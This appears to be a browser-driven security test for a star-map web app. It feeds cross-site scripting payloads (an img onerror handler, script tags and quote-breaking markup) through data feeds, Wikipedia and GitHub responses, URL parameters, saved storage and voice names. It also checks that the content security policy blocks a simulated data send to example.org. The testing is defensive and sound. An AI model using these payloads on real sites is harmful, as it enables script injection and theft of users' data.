// Every piece of text that comes from outside the site carries an attack: the daily feeds, Wikipedia, the star count, shared links,
// saved data, the names of voices. None of it may turn into anything but text. Then: the browser itself refuses foreign scripts.
import { DESKTOP, launch, open, report, URL_, wait } from "./lib.mjs";
const { check, note, end } = report("hostile"), browser = await launch();
const BAD = `"'><x-pwn></x-pwn><img src=x onerror="window.__owned=1"><script>window.__owned=1</script>`;
const keep = /^(\d|-|$)|T\d\d:|^(Go|TBC|TBD|Hold|https?:)/;
/** Adds the attack to every text in the data, except the fields the site compares with fixed words. */
const spoil = (v, k = "") => (typeof v === "string" ? (keep.test(v) || ["id", "kind", "cat", "method", "fields", "columns", "unit", "frame"].includes(k) ? v : v + BAD) : Array.isArray(v) ? v.map((x) => spoil(x, k)) : v && typeof v === "object" ? Object.fromEntries(Object.entries(v).map(([a, b]) => [a, spoil(b, a)])) : v);
const FEEDS = /data\/(satellites|exoplanets|news|launches|names|constellations|messier|deepsky)\.json/;
const wiki = { type: "standard", title: `Star${BAD}`, description: `star constellation galaxy planet nebula${BAD}`, extract: `A star, a galaxy, a nebula and a planet.${BAD}`, thumbnail: { source: `https://upload.wikimedia.org/x.jpg${BAD}` }, content_urls: { desktop: { page: `javascript:window.__owned=1` } },
  query: { pages: [{ title: `Star${BAD}`, extract: `Text${BAD}\n== Head${BAD} ==\nMore${BAD}`, thumbnail: { source: `javascript:window.__owned=1` }, pageimage: `x${BAD}`, imageinfo: [{ extmetadata: { Artist: { value: `<b>Me</b>${BAD}` }, LicenseShortName: { value: `CC${BAD}` } } }] }] } };
const stored = {
  "starmap.coached": "1", "starmap.class": BAD, "starmap.lang": BAD, "starmap.stars": JSON.stringify({ n: 5, at: Date.now(), x: BAD }), "starmap.recent": JSON.stringify([BAD, "Sirius"]), "starmap.badges": JSON.stringify([BAD, "perfect"]),
  "starmap.tallies": JSON.stringify({ days: [BAD], tours: [BAD] }), "starmap.mine": JSON.stringify([BAD]), "starmap.place": JSON.stringify({ lat: 12, lon: 79, name: BAD }), "starmap.birthday": BAD, "starmap.hiddenStars": BAD, "starmap.settings": JSON.stringify({ view: BAD, name: BAD }),
};
const watch = () => {
  window.__pwn = [];
  const saw = (root, what) => { if (root?.querySelector?.("x-pwn")) window.__pwn.push(what.slice(0, 160)); };
  for (const p of ["innerHTML", "outerHTML"]) { const d = Object.getOwnPropertyDescriptor(Element.prototype, p); Object.defineProperty(Element.prototype, p, { ...d, set(v) { const up = this.parentNode; d.set.call(this, v); if (/x-pwn/.test(String(v))) saw(p === "innerHTML" ? this : up, `${this.tagName}#${this.id}.${this.className}: ${String(v).slice(Math.max(0, String(v).indexOf("<x-pwn") - 90))}`); } }); }
  const add = Element.prototype.insertAdjacentHTML; Element.prototype.insertAdjacentHTML = function (w, v) { add.call(this, w, v); if (/x-pwn/.test(v)) saw(this.parentNode ?? this, `insertAdjacentHTML ${v}`); };
  window.open = () => ({ document: { open() {}, close() {}, write(h) { window.__printed = h; saw(new DOMParser().parseFromString(h, "text/html"), `printed page: ${h.slice(Math.max(0, h.indexOf("<x-pwn") - 90))}`); } }, focus() {}, print() {} });
  const voice = { name: `Voice"'><x-pwn></x-pwn>`, lang: `en-GB"'><x-pwn></x-pwn>`, voiceURI: `u"'><x-pwn></x-pwn>`, localService: true, default: true };
  try { speechSynthesis.getVoices = () => [voice]; speechSynthesis.speak = () => {}; window.SpeechSynthesisUtterance = class { constructor(t) { this.text = t; } addEventListener() {} }; } catch { /* fixed */ }
};
const page = await open(browser, { viewport: DESKTOP, at: `/?mine=${encodeURIComponent(BAD)}#map`, storage: stored, before: watch, intercept: async (r) => {
  const u = r.url(), json = (o) => r.respond({ status: 200, contentType: "application/json", headers: { "access-control-allow-origin": "*" }, body: JSON.stringify(o) });
  if (FEEDS.test(u)) return json(spoil(await (await fetch(u)).json()));
  if (new URL(u).hostname === "en.wikipedia.org") return json(wiki);
  if (new URL(u).hostname === "api.github.com") return json({ stargazers_count: BAD, name: BAD });
  return r.continue();
} });
const seen = [], look = async (where) => { await wait(500); const got = await page.evaluate(() => { const a = window.__pwn.splice(0); if (document.querySelector("x-pwn")) a.push("in the page"); if (window.__owned) a.push("IT RAN"); return a; }); if (got.length) seen.push(`${where}: ${got[0]}`); check(where, !got.length, got[0]); };
const click = (s, n = 0) => page.evaluate((s, n) => { const e = document.querySelectorAll(s)[n]; e?.click(); return !!e; }, s, n);
const home = async () => { await page.evaluate(() => { window.starmap.pages.close(); for (const d of document.querySelectorAll("dialog[open]")) d.close(); window.starmap.setView("planetarium"); }); await wait(300); };
await look("the start, with a poisoned link and poisoned saved data");
for (const q of ["sirius", "orion", "andromeda", "m42", "ngc 7000", "mars", "star", "x-pwn"]) { await home(); await page.evaluate((q) => { const i = document.querySelector("#search"); i.focus(); i.value = q; i.dispatchEvent(new Event("input", { bubbles: true })); }, q); await wait(250); await page.keyboard.press("Enter"); await wait(700); await click("[data-read], .details .links button"); await look(`search and its card: ${q}`); }
for (const v of ["horizon", "space", "objects"]) { await home(); await page.evaluate((v) => window.starmap.setView(v), v); await wait(500); if (v === "objects") { await click('.ov-card[data-id="m16"]'); await wait(900); } if (v === "horizon") await click("#whatsup"); await look(`view ${v}`); }
await home(); await page.evaluate(() => window.starmap.start("satellites")); await wait(3500); await look("satellites");
await page.evaluate(() => { const i = document.querySelector(".sat-search input"); i.value = "s"; i.dispatchEvent(new Event("input", { bubbles: true })); }); await wait(300); await click("[data-hit]"); await wait(900); await click("[data-passes], .sat-card button:not([data-card-close])"); await look("a satellite's card");
await home(); await page.evaluate(() => window.starmap.start("planets")); await wait(3500); await look("planetary systems"); await click("[data-planet]"); await wait(700); await look("a planet's card");
await home(); await page.evaluate(() => window.starmap.start("news")); await wait(1200); await look("news and launches"); await click("[data-story]"); await look("a news story");
for (const g of ["calendar", "meteors", "moon", "birthday", "worlds", "badges", "learn", "games", "discover", "offline", "teach", "maker", "daily", "con", "compare", "light", "hunt", "depth", "listen", "scale", "films", "hologram"]) {
  await home(); await page.evaluate((g) => window.starmap.start(g), g); await wait(500);
  if (g === "birthday") await page.evaluate(() => { const i = document.querySelector("#birth-date"); i.value = "2004-05-06"; i.dispatchEvent(new Event("change", { bubbles: true })); document.querySelector("#birthpanel .intro-launch").click(); });
  if (g === "teach") { await click("[data-plan]"); await wait(300); await page.evaluate((b) => { const i = document.querySelector("#teach-class"); if (i) i.value = b; }, BAD); await click("[data-teach-print]"); await wait(300); check("the worksheet is printed", (await page.evaluate(() => (window.__printed ?? "").length)) > 1000); }
  await look(`tool: ${g}`); await page.evaluate(() => window.starmap.closeHologram?.());
}
await home(); await page.evaluate(() => window.starmap.start("learn")); await click('[data-tour="highlights"]'); await wait(1500); await click("#tour-voice"); await wait(400); await look("a tour, with poisoned voice names");
await page.done();

// the same feeds with text where numbers and dates belong, and an attack behind every digit: nothing may trust a value for its place
{
  const twist = (v, k = "") => (typeof v === "number" ? `${v}${BAD}` : typeof v === "string" ? (["fields", "columns"].includes(k) ? v : v + BAD) : Array.isArray(v) ? v.map((x) => twist(x, k)) : v && typeof v === "object" ? Object.fromEntries(Object.entries(v).map(([a, b]) => [a, twist(b, a)])) : v);
  for (const [name, keepNumbers] of [["text for numbers", false], ["poisoned dates and codes", true]]) for (const [tool, then] of [["satellites", ["[data-hit]", "[data-passes]"]], ["planets", ["[data-planet]"]], ["news", ["[data-story]"]], ["calendar", [".cal-fold"]]]) {
    const p = await open(browser, { viewport: DESKTOP, at: `/?see=${encodeURIComponent(BAD)}&play=${encodeURIComponent(BAD)}#objects/${encodeURIComponent(BAD)}`, before: watch, ready: false, intercept: async (r) => {
      if (!/data\/(satellites|exoplanets|news|launches|messier|deepsky)\.json/.test(r.url())) return r.continue();
      const j = await (await fetch(r.url())).json(), bend = (v, k = "") => (keepNumbers && typeof v === "number" ? v : Array.isArray(v) ? v.map((x) => bend(x, k)) : v && typeof v === "object" ? Object.fromEntries(Object.entries(v).map(([a, b]) => [a, bend(b, a)])) : twist(v, k));
      return r.respond({ status: 200, contentType: "application/json", body: JSON.stringify(bend(j)) });
    } });
    await p.waitForFunction(() => window.starmap?.gmax > 0, { timeout: 60000 }); await p.evaluate((t) => window.starmap.start(t), tool); await wait(3500);
    if (tool === "satellites") await p.evaluate(() => { const i = document.querySelector(".sat-search input"); if (i) { i.value = "s"; i.dispatchEvent(new Event("input", { bubbles: true })); } });
    for (const s of then) { await wait(400); await p.evaluate((s) => document.querySelector(s)?.click(), s); } await wait(900);
    const got = await p.evaluate(() => { const a = window.__pwn.splice(0); if (document.querySelector("x-pwn")) a.push("in the page"); if (window.__owned) a.push("IT RAN"); return a; });
    if (got.length) seen.push(`${tool}, ${name}: ${got[0]}`); check(`${tool}, ${name}`, !got.length, got[0]); await p.done();
  }
}

// the browser's own guard: even if something slipped through, it would not run, load or send
{
  const p = await open(browser, { viewport: DESKTOP }), csp = await p.evaluate(() => document.querySelector('meta[http-equiv="Content-Security-Policy"]')?.content ?? "");
  check("the page has a content security policy", /script-src 'self'/.test(csp) && /object-src 'none'/.test(csp) && /base-uri 'none'/.test(csp) && !/script-src[^;]*unsafe/.test(csp), csp.slice(0, 200));
  const r = await p.evaluate(async () => {
    const out = {}; const s = document.createElement("script"); s.textContent = "window.__inline=1"; document.body.append(s); out.inline = !!window.__inline;
    const d = document.createElement("div"); d.innerHTML = '<img src="x" onerror="window.__handler=1">'; document.body.append(d); await new Promise((r) => setTimeout(r, 500)); out.handler = !!window.__handler;
    out.evaluated = (() => { try { return (0, eval)("1+1") === 2; } catch { return false; } })();
    out.sent = await fetch("https://example.org/?stolen=1", { mode: "no-cors" }).then(() => true, () => false); return out;
  });
  const refused = p.errors.filter((e) => /Content Security Policy/i.test(e)).length;
  check("an added script does not run", !r.inline); check("a script in a picture's error handler does not run", !r.handler); check("text cannot be run as code", !r.evaluated); check("nothing can be sent to another site", !r.sent && refused > 0, JSON.stringify(r)); await p.done();
}
if (seen.length) note(`${seen.length} places let it through`);
await browser.close(); end();
